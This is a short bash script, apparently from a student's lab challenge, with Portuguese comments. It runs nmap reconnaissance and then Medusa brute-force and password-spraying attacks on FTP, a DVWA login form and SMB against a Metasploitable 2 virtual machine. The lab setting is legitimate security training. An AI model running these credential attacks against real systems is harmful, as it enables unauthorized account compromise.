#!/bin/bash
# Comandos usados no desafio de Brute Force com Medusa
# Ambiente: Kali Linux (atacante) + Metasploitable 2 (alvo) em rede host-only
#
# Substitua <IP_METASPLOITABLE> pelo IP real da VM alvo antes de rodar.

IP="<IP_METASPLOITABLE>"

echo "== Reconhecimento =="
nmap -sV -p 21,22,139,445,80 "$IP"

echo "== Ataque 1: Forca bruta FTP =="
medusa -h "$IP" -U ../wordlists/users.txt -P ../wordlists/passwords.txt -M ftp | tee resultado_ftp.txt

echo "== Ataque 2: Forca bruta no formulario web do DVWA =="
medusa -h "$IP" -U ../wordlists/users.txt -P ../wordlists/passwords.txt -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -T 10 | tee resultado_dvwa.txt

echo "== Ataque 3: Enumeracao + password spraying em SMB =="
enum4linux -U "$IP" | tee enum_smb.txt
medusa -h "$IP" -U ../wordlists/users_smb.txt -p "123456" -M smbnt | tee resultado_smb.txt
